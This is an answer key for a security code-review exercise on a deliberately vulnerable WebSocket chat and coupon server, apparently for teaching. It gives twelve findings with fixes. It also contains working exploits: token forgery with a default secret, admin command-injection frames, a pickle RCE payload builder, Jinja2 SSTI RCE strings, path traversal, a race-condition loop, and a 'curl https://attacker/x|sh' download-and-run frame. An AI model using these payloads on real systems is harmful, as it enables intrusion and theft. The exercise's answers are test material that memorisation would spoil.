# Code review #03: WebSocket chat / coupon server (answer key)

Snippet: [ws_chat_03.py](ws_chat_03.py)

## Testing with websocat

Install: `winget install websocat`. Run the server with `python ws_chat_03.py` (needs `pip install "websockets<14" jinja2`, and a `logs/` folder with at least one `.log` file for the `export` test).

**Connect with a forged token** (works because `WS_SECRET` defaults to `"dev-secret"`, finding 4):

```powershell
python -c "import hmac,hashlib; print('alice.' + hmac.new(b'dev-secret', b'alice', hashlib.sha256).hexdigest())"
```

```powershell
websocat "ws://localhost:8765/ws?token=alice.<paste-the-hash>"
```

**Connect with a cookie instead** (tests the `authenticate()` cookie path against the hardcoded `SESSIONS` entry):

```powershell
websocat -H="Cookie: sid=a1b2c3" ws://localhost:8765/ws
```

Once connected, type one JSON frame per line:

Admin RCE (finding 1, `role` taken from the message body):
```
{"op":"admin","role":"admin","cmd":"whoami"}
```

SSTI probe (finding 3):
```
{"op":"banner","room":"{{7*7}}"}
```

Path traversal (finding 7 — remember the forced `.log` suffix, so the path must still end `.log`):
```
{"op":"export","room":"../../etc/passwd"}
```

Pickle RCE (finding 2) — build the payload first:
```powershell
python -c "
import pickle, base64, os
class P:
    def __reduce__(self):
        return (os.system, ('whoami',))
print(base64.b64encode(pickle.dumps(P())).decode())
"
```
then send:
```
{"op":"restore","state":"<paste-the-base64>"}
```

**One-shot, non-interactive** (send one line and print the reply):

```powershell
echo '{"op":"redeem","code":"WELCOME10"}' | websocat -n1 "ws://localhost:8765/ws?token=alice.<hash>"
```

**Redeem race (finding 9)** needs several concurrent connections — one-shot calls in parallel:

```powershell
for ($i=0; $i -lt 20; $i++) {
    Start-Job { echo '{"op":"redeem","code":"WELCOME10"}' | websocat -n1 "ws://localhost:8765/ws?token=alice.<hash>" }
}
Get-Job | Wait-Job | Receive-Job
```

## Findings, ordered by priority

| # | Location | Vulnerability | CWE | Auth needed | Severity |
|---|---|---|---|---|---|
| 1 | `op: admin` | Role taken from the message body (`msg.get("role", me["role"])`) plus `os.system(msg["cmd"])` = RCE | 915, 78 | Any user | Critical |
| 2 | `op: restore` | `pickle.loads` on client data (RCE), also lets you overwrite `BALANCES` | 502 | Any user | Critical |
| 3 | `op: banner` | SSTI: user input concatenated into a Jinja2 `Template` source (RCE) | 1336 | Any user | Critical |
| 4 | `authenticate()` / `SECRET` | Publicly known default secret (`"dev-secret"`) lets anyone forge a token for any user. Token is an HMAC of the username only: no expiry, no replay protection. `==` compare is not constant-time | 1391, 798, 208, 613 | None | Critical (if env unset) |
| 5 | `authenticate()` cookie path | No `Origin` check: Cross-Site WebSocket Hijacking. A malicious page opens `wss://chat.example.com/ws`, the browser attaches `sid`, and the page then sends any frame as the victim | 1385 | A victim visits the attacker's page | High |
| 6 | `join` / `say` | No authorization on the `staff` room: anyone can join, read its history and post to it. `say` does not even require membership | 862, 639 | Any user | High |
| 7 | `op: export` | Path traversal. `.log` suffix is forced, so you can only read `*.log` files, but that includes app and proxy logs containing tokens | 22 | Any user | High |
| 8 | token in query string plus `log.info(path)` and `log.exception(raw)` | Tokens land in app logs, proxy access logs and browser history. Raw messages (pickle blobs, etc.) are logged too | 598, 532 | None | Medium |
| 9 | `op: redeem` | TOCTOU race: `await asyncio.sleep(0)` sits between the `used` check and `used = True` | 362 | Any user | Medium (depends on what balance buys) |
| 10 | `serve(...)` and `broadcast` | `max_size=None`, `ping_interval=None`, unbounded `history`, no rate limit or connection cap. Sequential `await ws.send` lets one stalled client block the room | 770, 400 | Any user | Medium |
| 11 | `except Exception` | `repr(e)` is returned to the client (CWE-209). It also tells you whether your pickle ran. A `ConnectionClosed` raised inside `broadcast` aborts delivery to the remaining members | 209, 755 | Any user | Low |
| 12 | `serve("0.0.0.0")` | Plain `ws://` on all interfaces. Hitting the port directly bypasses the TLS and anything else the proxy enforces | 319 | n/a | Low |

## Details

### 1. `admin`: client-controlled role then RCE
```python
if msg.get("role", me["role"]) == "admin":
    os.system(msg["cmd"])
```
- This is the "role from the request body" pattern from #02. The `msg.get` default only applies when the client omits the key, so the client just sends it.
- **Frame:** `{"op":"admin","role":"admin","cmd":"curl https://attacker/x|sh"}`
- The output is blind (`os.system` returns an int), so use a reverse shell or out-of-band exfil.
- **Fix:** authorize on `me["role"]` only, never on message fields. Drop `os.system` entirely, or use an allowlist of named actions.

### 2. `restore`: pickle
```python
state = pickle.loads(base64.b64decode(msg["state"]))
```
```python
import pickle, base64, os
class P:
    def __reduce__(self): return (os.system, ("id",))
print(base64.b64encode(pickle.dumps(P())).decode())
```
- **Frame:** `{"op":"restore","state":"<b64>"}`
- Code runs during `loads`. Afterwards `BALANCES.update(<int>)` raises `TypeError`, and the handler sends it back via `repr(e)` (finding 11), so you get a free "it ran" signal.
- Even a harmless pickle (a dict) can set any balance.
- **Fix:** JSON plus schema validation. If you need integrity, sign with HMAC and use a real key.

### 3. `banner`: SSTI
```python
Template("<b>{{ user }}</b> joined " + msg["room"])
```
- **Probe:** `{"op":"banner","room":"{{7*7}}"}` returns `... joined 49`.
- **RCE:** `{{cycler.__init__.__globals__.os.popen('id').read()}}`, and `{{config}}`-style reads work too.
- **Fix:** `Template("<b>{{ user }}</b> joined {{ room }}").render(user=..., room=msg["room"])`. Use a `SandboxedEnvironment` if templates must be dynamic.

### 4. `authenticate()`: why the token path is broken
- `SECRET` defaults to `"dev-secret"`. You don't brute force a default, you just know it (it's in the source).
- **Forge:** `sig = hmac_sha256("dev-secret", "alice")` and connect to `/ws?token=alice.<sig>`. No account needed.
- **Important:** the token path hard-codes `role: "user"`, so forging a token does **not** give admin. Admin comes from finding 1, not from the token.
- `api_token(user) == user + "." + sig` is a non-constant-time compare. Use `hmac.compare_digest`.
- The token has no expiry and no nonce, so a leaked token is valid forever (finding 8 makes leaks easy).
- **Fix:** fail startup if the secret is unset, use JWT with `exp`, and send the token in a first message or the `Sec-WebSocket-Protocol` header, not the URL.

### 5. CSWSH
- WebSocket handshakes aren't covered by CORS. The server must check `Origin` itself, and it doesn't.
- The attacker page does `new WebSocket("wss://chat.example.com/ws")`, and the browser sends the victim's `sid` cookie.
- Chrome's Lax-by-default blocks this from a *cross-site* page. It still works if the cookie is `SameSite=None`, in browsers without that default, or from a sibling subdomain (same-site).
- **Chain:** CSWSH (5) + banner SSTI (3) = an attacker who has no account runs code on the server just by luring any logged-in user. Even without the cookie, CSWSH lets the page read private history (6).
- **Fix:** allowlist `Origin` in the handshake (`websockets.serve(..., origins=[...])`), set `SameSite=Strict` or Lax, and use a CSRF-style token in the first message.

### 6. Room authorization
- `join` only checks that the room exists (an unknown room gives `KeyError`, which leaks via 11). The `private` flag is never read.
- `{"op":"join","room":"staff"}` returns the staff history, and `say` posts to any room without joining.
- `text` is relayed raw, so if the client renders it as HTML this is stored XSS.

### 7. `export`: path traversal
```python
open(f"logs/{msg['room']}.log")
```
- There is no shell, so `" & cat ..."` command injection does nothing. This is a plain path join.
- The `.log` suffix means `/etc/passwd` and the `.py` file are **not** readable. Python 3 rejects `\x00`, so you can't truncate the suffix.
- **Payload:** `{"op":"export","room":"../../var/log/nginx/access"}`. Proxy access logs contain every `?token=...` URL (finding 8), so you can steal tokens and impersonate users.
- **Fix:** resolve the path, check it is under the log directory (`Path.resolve().is_relative_to(base)`), and validate the room against `ROOMS`.

### 9. `redeem`: race
- The coupon value is a server-side constant, so there are **no negative amounts** here.
- One connection is processed sequentially (`async for`), so the race needs several connections. Each pauses at `sleep(0)` after passing the `used` check.
- **Exploit:** open ~20 connections, send `{"op":"redeem","code":"WELCOME10"}` on all at once, and the balance is credited ~20 times.
- **Fix:** mark the coupon used *before* any `await` (or use an `asyncio.Lock` or a DB atomic update).

### 10. DoS
- `max_size=None` allows unbounded frames (the library default is 1 MiB), so a 2 GB frame exhausts memory.
- `ping_interval=None` means dead connections never time out, and `members` leaks them.
- `broadcast` awaits sends one by one, so one slow reader stalls the room. History grows without bound.
- **Fix:** `max_size=2**16`, keepalive pings, per-connection rate limits, bounded history, and `asyncio.gather` or send queues with timeouts.

## Chains
1. **Any user to RCE (fastest):** register or forge a token (4), then `admin` with `role:"admin"` (1). Or `banner` (3), or `restore` (2).
2. **No account at all:** forge a token with the default secret (4) and run chain 1.
3. **Zero-click via victim:** CSWSH (5) driving `banner` or `admin` with the victim's session.
4. **Token theft:** query-string token logged (8), read via `export` traversal (7), impersonate the user (and read the `staff` room via 6).
